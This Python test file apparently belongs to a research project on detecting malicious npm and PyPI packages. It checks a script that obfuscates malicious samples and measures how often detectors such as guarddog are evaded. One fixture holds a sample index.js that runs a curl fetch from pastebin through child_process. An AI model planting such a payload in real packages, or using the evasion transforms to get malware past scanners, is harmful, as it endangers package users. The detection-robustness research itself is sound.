"""Kiem tra scripts/run_robustness.py: tao cap mau va ghep ty le ne phat hien (T55)."""

import hashlib
import importlib.util
import io
import json
import tarfile
from pathlib import Path

import pytest

from kltn.data.archive import read_archive

_ROOT = Path(__file__).resolve().parents[2]
_spec = importlib.util.spec_from_file_location("run_robustness", _ROOT / "scripts/run_robustness.py")
rr = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(rr)


def _targz(members: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        for name, data in members.items():
            info = tarfile.TarInfo(f"package/{name}")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


@pytest.fixture
def base(tmp_path):
    archive = tmp_path / "pkg.tgz"
    archive.write_bytes(_targz({
        "package.json": b'{"name": "a", "version": "1", "main": "index.js"}',
        "index.js": b'const cp = require("child_process");\ncp.execSync("curl https://pastebin.com/x");\n',
    }))
    jobs = tmp_path / "jobs.json"
    jobs.write_text(json.dumps([{
        "sample_id": "npm:a@1", "ecosystem": "npm", "package": "a", "version": "1",
        "archive_path": str(archive), "sha256": hashlib.sha256(archive.read_bytes()).hexdigest(),
        "label": "malicious"}]), encoding="utf-8")
    return tmp_path, jobs, archive


def test_build_makes_pairs_jobs_and_signal_deltas(base):
    tmp_path, jobs, _ = base
    out = tmp_path / "out"
    assert rr.main(["build", "--jobs", str(jobs), "--out-dir", str(out),
                    "--transforms", "string_split", "call_indirection"]) == 0

    pairs = rr.read_jsonl(out / "pairs.jsonl")
    assert {p["transform"] for p in pairs} == {"string_split", "call_indirection"}
    split = next(p for p in pairs if p["transform"] == "string_split")
    assert split["sha256_before"] != split["sha256_after"] and split["changes"] >= 1

    job_rows = json.loads((out / "jobs_string_split.json").read_text())
    arc = Path(job_rows[0]["archive_path"])
    assert arc.exists()
    assert hashlib.sha256(arc.read_bytes()).hexdigest() == job_rows[0]["sha256"]
    content = read_archive(arc)
    index = content.get("index.js")
    assert index is not None and "pastebin.com" not in index.text()

    signals = (out / "static_signals.csv").read_text(encoding="utf-8")
    assert "n_suspicious_hosts_before" in signals and "n_suspicious_hosts_after" in signals
    config = json.loads((out / "build_config.json").read_text())
    assert config["base_samples"] == 1 and config["transforms"] == ["string_split",
                                                                     "call_indirection"]


def test_build_skips_a_hash_mismatch(base):
    tmp_path, jobs, archive = base
    archive.write_bytes(_targz({"package.json": b"{}"}))  # khac hash da ghi trong jobs
    out = tmp_path / "out"
    assert rr.main(["build", "--jobs", str(jobs), "--out-dir", str(out)]) == 0
    config = json.loads((out / "build_config.json").read_text())
    assert config["base_samples"] == 0
    assert config["skipped"][0]["reason"] == "archive_hash_mismatch"


def test_build_rejects_an_unregistered_transform(base):
    _, jobs, _ = base
    assert rr.main(["build", "--jobs", str(jobs), "--out-dir", str(jobs.parent / "o"),
                    "--transforms", "rot13"]) == 2


def test_evaluate_joins_before_and_after_into_an_evasion_table(tmp_path):
    split = tmp_path / "split.csv"
    split.write_text("sample_id,ecosystem,label,date,cluster_id,split\n"
                     "npm:a@1,npm,malicious,2026-01-01,c,test\n"
                     "npm:b@1,npm,malicious,2026-01-01,c,test\n"
                     "pypi:ok@1,pypi,benign,2026-01-01,c,test\n", encoding="utf-8")

    def preds(path, rows):
        rr._write_jsonl(path, rows)

    before = tmp_path / "gd_before.jsonl"
    after = tmp_path / "gd_split.jsonl"
    preds(before, [{"sample_id": "npm:a@1", "status": "malicious"},
                   {"sample_id": "npm:b@1", "status": "malicious"}])
    # Sau bien doi: a bi doi thanh benign (ne), b van bi bat.
    preds(after, [{"sample_id": "npm:a@1", "status": "benign"},
                  {"sample_id": "npm:b@1", "status": "malicious"}])
    out = tmp_path / "out"
    assert rr.main(["evaluate", "--split", str(split), "--original", f"guarddog={before}",
                    "--transformed", f"guarddog:string_split={after}", "--out-dir", str(out)]) == 0
    (row,) = json.loads((out / "evasion_summary.json").read_text())["rows"]
    assert row["method"] == "guarddog" and row["transform"] == "string_split"
    assert row["detected_before"] == 2 and row["detected_after"] == 1
    assert row["evaded"] == 1 and row["evasion_rate"] == 0.5


def test_evaluate_needs_original_predictions_for_each_method(tmp_path):
    split = tmp_path / "split.csv"
    split.write_text("sample_id,ecosystem,label,date,cluster_id,split\n"
                     "npm:a@1,npm,malicious,2026-01-01,c,test\n", encoding="utf-8")
    after = tmp_path / "ml_split.jsonl"
    rr._write_jsonl(after, [{"sample_id": "npm:a@1", "status": "benign"}])
    assert rr.main(["evaluate", "--split", str(split), "--original", "guarddog=/x",
                    "--transformed", f"ml:string_split={after}", "--out-dir",
                    str(tmp_path / "o")]) == 2
